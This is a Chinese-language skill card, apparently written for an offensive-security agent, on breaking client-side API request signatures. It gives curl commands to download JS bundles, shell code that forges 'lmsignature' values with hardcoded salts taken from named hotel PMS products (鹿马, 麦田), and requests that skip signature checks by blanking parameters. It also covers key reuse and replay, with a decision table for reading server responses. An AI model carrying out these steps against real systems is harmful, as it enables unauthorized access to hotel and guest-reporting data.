---
name: signature-gate-bypass
aliases: ["客户端签名能不能绕", "签名校验是硬编码的盐", "把校验条件置空就过了"]
description: 打客户端签名闸门：硬编码盐、条件校验置空、密钥复用。
version: 1.0.0
author: TGSEC
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [signature, hmac, md5, sha1, client-side-crypto, bypass, oracle, api]
    related_skills: [frontend-key-material-replay, signed-request-replay, offline-api-signer-replication, api-crypto-analysis, webapp-api-crypto-reverse, hotel-pms-unauth-surface]
---

# 客户端签名闸门的三类破法

`sign` / `lmsignature` / `X-Sign` 这类请求签名的保护强度，**不取决于算法**，取决于两件事：
签名输入里有没有**客户端可控的空值**，以及密钥在不在**客户端**。
按下面三类依次验，通常 10 分钟内定性。

## 0. 先找签名函数（不要猜）

```bash
# 下 bundle（静态资源通常免鉴权）
curl -sk "https://<host>/Scripts/common/base.js" -o base.js
curl -sk "https://<host>/static/js/app.<hash>.js" -o app.js

# 定位
grep -nE 'sign|signature|_sign|X-Sign|sha1|sha256|md5|hmac|CryptoJS|hex_md5|createHash' base.js app.js | head -40
```

命中后看三件事：**输入拼接顺序**、**是否有 `toLowerCase()` / `toUpperCase()`**、**是否二次编码**。

麦田（`/Scripts/common/base.js`，144KB）原型：

```js
var sin_dec = (dataparam ? dataparam + "&" : "")
            + "login_chainid=" + CRM.user.chain_id() + "&login_brandid=" + CRM.user.brand_id()
            + "&_=" + Date.getTime() + "&token=" + CRM.user.token();
var _sing = sha1.hex_sha1(sin_dec.toLowerCase());
_p["url"] = _p["url"] + "?" + _dp + "&sign=" + _sing;
// reparam(): _s += "&" + i + "=" + encodeURIComponent(encodeURIComponent(obj[i]));  ← 双重编码
```

鹿马（`app.*.js` 请求拦截器）：

```js
lmsignature = md5( 秒级时间戳 + <硬编码盐> + JSON.stringify(排序键后的请求体) )
lmts        = 同一时间戳
```

## 1. 破法一：盐 / 密钥硬编码

客户端能算的东西，攻击者也能算。**这不是"绕过"，是"闸门本来就没锁"**。

| 目标 | 硬编码材料 | 出处 |
|---|---|---|
| 鹿马 appstaff `/gw/*` | 盐 `lmrjhotel` | `app.5e77...js` 拦截器 |
| 鹿马 manage | 盐 `PMSAPT1032` | demo 构建 `app.ff31...js` |
| 鹿马 口令 | `md5("lumous" + 明文)` | `demo_app.js` |
| 鹿马 登录加密 | AES-CBC/PKCS7 key/IV 明文 | 同 bundle |

复现：

```bash
TS=$(date +%s); BODY='{}'
SIG=$(printf "%s" "${TS}lmrjhotel${BODY}" | md5sum | cut -d' ' -f1)
curl -sk -X POST "https://<host>/gw/breakfast/lmBreakfastConfig/getConfigList" \
  -H "Content-Type: application/json;charset=UTF-8" \
  -H "lmsignature: $SIG" -H "lmts: $TS" -d "$BODY"
```

**三个必查细节**：
- `toLowerCase()` —— 麦田把整个 `sin_dec` 转小写再 SHA1。忘了这点算出来的签名永远错。
- **双重 URL 编码** —— 签名时用原始值，传输时 `encodeURIComponent` 两次，服务端解码两次再验。
  签名对不上先怀疑这一层。
- **JSON 键序** —— 鹿马明确"排序键后的请求体"，不排序则哈希不同。

## 2. 破法二：条件校验（本卡最有价值）

**机制**：签名输入里含**客户端参数**（如 `login_chainid` / `login_brandid` / `token`）。
服务端验签时，若这些参数为**空**，它用"会话侧的空值"重算期望签名 ——
而攻击者同样传空值 → 两边都是空 → **天然对齐，验签恒过**。

麦田实测（`/api/GetsysUserList`，六个用例）：

| 用例 | 响应 | 判读 |
|---|---|---|
| `chainid=0&brandid=0&sign=<正确>` | `签名错误` | 非空 → 验签生效 |
| `chainid=1&brandid=1&sign=deadbeef` | `签名错误` | 非空 → 验签生效 |
| **`chainid=&brandid=&sign=deadbeef`** | `系统出现小问题了，程序猿在加班处理中` | **验签被跳过，进业务层** |
| **`chainid=&brandid=`（无 sign）** | 同上 | 无签名也进业务层 |
| `chainid=&brandid=&sign=000...0`（64 个 0） | 同上 | 垃圾签名也过 |
| `chainid=&brandid=&sign=deadbeef`（无 token） | 同上 | token 也不需要 |

```bash
# 跳过验签
curl -sk -X POST 'https://<host>/api/GetsysUserList?login_chainid=&login_brandid=&_=1700000000000&token=&sign=deadbeef'
# 对照：验签生效
curl -sk -X POST 'https://<host>/api/GetsysUserList?login_chainid=0&login_brandid=0&_=1700000000000&token=&sign=deadbeef'
```

### 通用置空实验（标准动作）

对签名输入里的**每一个参数**，做一次「置空 + 垃圾签名」：

```
for p in <签名输入里的每个参数>:
  请求 = 正常请求，但 p="" , sign=deadbeef
  若响应从「签名错误」变成「业务层错误/业务数据」→ p 是条件校验开关
```

**判据是响应文本的差异**，不是状态码：

| 响应 | 含义 |
|---|---|
| `签名错误` / `invalid signature` / `sign error` | 验签生效 |
| `未知错误` / `unknown error` | 签名不通过（算法不对） |
| `INVALID TOKEN` / `请重新登录` | **签名已过**，只剩 token |
| `系统出现小问题了` / 业务异常 | **验签被跳过**，已进业务层 |
| 200 + 数据 | 全线通过 |

**两类响应都要区分**：`未知错误` 和 `请重新登录` 只差一层 —— 前者是签名没过，后者是签名过了但 token 没过。
很多报告把这两个混为一谈，导致"签名不可绕"的错误结论。

## 3. 破法三：密钥复用

一套密钥在多个通道复用，逆出一处等于通吃。

鹿马实证：登录用 AES-CBC key/IV → **原样复用为 PSB 适配器的 `encodeKey/encodeIv`**。
即：逆出登录加密 = 拿到公安报送通道的加密能力。

检查清单：
- 登录体的 AES key/IV 是否出现在其它 `encode*` / `encrypt*` / `sign*` 函数里
- 前端 `config.js` / `env.js` 里的 `appKey` / `secret` / `salt` 是否被多个模块 import
- 移动端：APK 里的 key 是否同时出现在 H5 bundle（同底座多端）

## 4. 重放与时间窗

- **时间戳窗口**：秒级 `ts` 常见 ±300s 容差。窗口内可**无限重放同一请求**（含写操作）。
- **无 nonce** = 可重放；有 nonce 但服务端不查重 = 一样可重放。测法：同一请求连发 3 次，
  看第 2/3 次是否返回不同错误。
- **`_=Date.getTime()` 是毫秒**（麦田），`lmts` 是**秒**（鹿马）—— 单位搞错就是"未知错误"。

## 5. 什么时候该停

签名层定性后，只有三条路：
1. 签名已破 → 直接打业务面（转 `api-authz-idor-testing`）；
2. 签名不可破但**验签在鉴权之后** → 找会话（token 泄露 / 固定 / 可预测）；
3. 签名不可破且**验签在鉴权之前** → 这条链到此为止，转别的入口（上传 / SSO / 本地服务）。

不要在"再猜一版盐"上耗时间 —— 盐要么在 bundle 里，要么就不在客户端，猜是猜不出来的。

## 6. 坑

- **别只试一种编码**：`sha1(原文)` / `sha1(小写)` / `sha1(双重编码后)` 三种都要试，
  一次失败不代表算法不对。
- **别忽略 `Content-Type`**：有的服务端按 `charset` 分支选验签实现。
- **别把「未知错误」当「验签过了」**：这是最常见的误判。只有出现 token 相关错误才算过。
- **别用生产做置空实验的批量扫描**：一次请求就够定性，重复发只会触发风控。
- **`sign` 参数名大小写**：`sign` / `Sign` / `X-Sign` / `signature` 各试一次（有的框架大小写敏感）。
